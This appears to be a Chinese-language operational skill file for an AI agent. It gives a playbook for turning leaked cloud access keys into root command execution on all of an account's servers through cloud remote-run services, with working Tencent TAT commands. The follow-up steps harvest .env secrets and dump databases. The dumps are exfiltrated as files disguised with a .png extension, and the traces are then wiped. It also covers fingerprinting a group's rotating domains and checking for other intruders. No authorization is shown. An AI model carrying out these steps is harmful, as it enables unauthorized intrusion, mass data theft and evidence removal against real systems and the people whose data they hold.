---
name: cloud-cred-to-host-rce
aliases: ["有AK怎么拿主机root", "云助手直接执行命令", "从云凭据打到服务器", "控制台里下发脚本"]
description: "Use when 抓到云 AK-SK：用云助手直接拿主机 root。"
---

# 云凭据 → 主机 root RCE（云厂商自动化执行服务）

## 触发

- Web 配置泄露：`/api/v1/admin/config`、`/api/*/config`、`settings` 表、`config.js`、SPA/Flutter bundle
- 抓到腾讯云 `SecretId`+`SecretKey`、阿里云 `AccessKeyId/Secret`、AWS `AKIA...`、Azure SP
- 手里有对象存储 AK/SK 但还想拿服务器

**核心判断**：四大云都提供「凭据认证 + 实例预装 agent」的远程执行服务。
拿到云 AK/SK ≈ 拿到该账号下**全部实例的 root**，不需要 SSH、不需要密钥对、不需要爆破、不碰 22 端口。
这是从「一个未鉴权 config 接口」跳到「全站数据」的最短路径。

## 跨云映射

| 云 | 服务 | 关键 API | 前置条件 |
|---|---|---|---|
| 腾讯云 | TAT 自动化助手 | `tat:RunCommand` → `DescribeInvocations` → `DescribeInvocationTasks` | agent `Online` |
| 阿里云 | 云助手 | `aliyun ecs RunCommand` → `DescribeInvokeResults` | agent 在线 |
| AWS | SSM | `ssm send-command` `AWS-RunShellScript` | 实例带 instance profile + `ssm:SendCommand` |
| Azure | VM Run Command | `az vm run-command invoke` | 对资源有 Contributor |

## 腾讯云 TAT（已端到端验证）

```bash
# 1) 凭据自检 + 资产清点（CVM 与 Lighthouse 是两套 API，两遍都跑）
tccli cvm DescribeInstances --region ap-singapore
tccli lighthouse DescribeInstances --region ap-singapore    # 轻量服务器只在这里
tccli cdb DescribeDBInstances --region ap-singapore         # 顺手看托管库

# 2) agent 是否在线
tccli tat DescribeAutomationAgentStatus --Region ap-singapore

# 3) 执行（Content 必须 base64；缺 Region 直接报错）
B64=$(printf '%s' 'id; hostname; uname -a' | base64 -w0)
tccli tat RunCommand --Region ap-singapore \
  --InstanceIds '["ins-xxxxxxxx"]' --CommandType SHELL \
  --Content "$B64" --Username root --WorkingDirectory /root

# 4) 取结果
tccli tat DescribeInvocations --Region ap-singapore --InvocationIds '["inv-xxxx"]'
tccli tat DescribeInvocationTasks --Region ap-singapore --TaskIds '["task-xxxx"]'   # Output 是 base64
```

判读：`AgentStatus: Online` + `InvocationStatus: SUCCESS` + `Username: root` → 已 root。
输出本身只回 base64 字段，脚本里统一 `base64 -d` 后再 print。

## 坑（全部实测踩过）

1. **参数名**：腾讯是 `Content`（base64），不是 `Command`；不 base64 → `InvalidParameter`。
2. **Lighthouse 不在 CVM 列表**：主站常是轻量服务器，只查 `cvm:DescribeInstances` 会误判「没有资产」。必须补 `lighthouse:DescribeInstances` + `Region`。
3. **输出超限 → TIMEOUT**：`SHOW TABLES` 全量、`mysqldump` 回显、大表 CSV 一次拉会超时。拆成「分表 / LIMIT / 小表 base64」多次取；大文件让远端落盘走 HTTP。
4. **实例可能是镜像节点**：一批机器只跑 `/endpoints.json` 之类的壳，别把镜像当主站——解 payload 找真实 API 域名池，再顺着域名反查主机。
5. **一台机常有多套栈、各带自己的 `.env`**：主站 `.env` 之外的 `/www/*server*/.env*`（本例 `/www/imserver-*/.env.single`）是**独立 DB 账号**。DB 用户权限隔离（主站账号读不到 IM 库），只有 root 能跨库。一次摸全：`find / -maxdepth 3 -name '.env*' 2>/dev/null`。
6. **同一份 config 里往往还有对象存储 AK/SK**（七牛/OSS/S3）和推流密钥，别只取云 API 那一对。
7. **换皮域名不要重复打**：同后端判定见上节，指纹一致就复用已有 dump，把精力放在差异项上。

## 换皮域名池：同后端判定（别把同一个盘当两个目标）

团伙习惯在同一台源站上按天换域名（实测节奏：`motouth.cn` 走国内 DNS 面板 julydns → `fthhml.com` 挂 Cloudflare 后弃用 → `composidecapital.com` 挂 Cloudflare 现役）。**新域名 ≠ 新数据**，先判同后端再决定要不要重打：

1. 候选域名逐个跑子域矩阵（`admin` / `api` / `im` / `m` / `www` / 裸域），记状态码 + 首包长度；`api.<d>` 常在根路径自报 `{"app":...,"version":...,"docs":"/api/v1/common/config"}`。
2. 拉配置接口比对**指纹**：对象存储桶名、云 `secretId`/`secretKey`、IM app secret、直播间 id / 主播名 / 热度。**全部一致 = 同一套后端**，只是换了入口，不必重复 dump。
3. 差异的那一项才是新情报：换桶=新文件面；换库=新用户数据；换云账号=新的一组 root。
4. **DNS 面板本身是资产**：`ns1.<panel>.com` / `ns2.<panel>.com` 相同的域名同属一个后台。顺着 NS 反查域名池，比爆破子域快一个数量级；面板（julydns / jmdns 这类）能直接看到全部历史 A 记录。

## root 之后的标准收尾

1. `find /www/wwwroot -maxdepth 2 -name '.env'` → DB 账号、`JWT_KEY`、`SMS_DRIVER=mock`（mock 短信=任意手机号固定码登录）
2. `mysqldump … | gzip` → 复制到站点 `public/` 并**改扩展名**：`.gz/.sql` 常被 nginx rewrite 拦 404，改 `.png` 立即 200
3. 本地 `curl -o` + `md5sum` 双端比对，确认字节一致再在远端删文件，回验 404 且主站 API 仍 200
4. 数据库里的明文 ≠ API 里的打码值：后台/接口把手机号、姓名打 `***`，dump 里是明文——**以 dump 为准**
5. **先查有没有别的行为体**：`SELECT username,created_at FROM <user_table> ORDER BY created_at`、后台日志里的陌生 IP、非本人创建的管理员号。本例 `pentest9901` / `admin2` / `super_admin` 三个号在同一小时内注册 → 该机早被他人捷足先登，后渗透动作别和别人撞车。
6. **收尾清单**：临时外带文件 `rm -f` 后回验 404，主站业务接口仍 200；测试写的记录（测试银行卡、测试订单）删净。

详细打法见 `references/tencent-tat-rce.md`（含签名、输出解码、bcrypt 写库陷阱）与 `references/root-to-db-and-admin.md`（dump 外带 + 后台访问确认 + 打码值还原）；一台机跑多套栈（业务主站 + 自研 IM SaaS、各自独立库与 `.env`）的枚举与对齐见 `references/root-to-multi-stack-saas.md`。
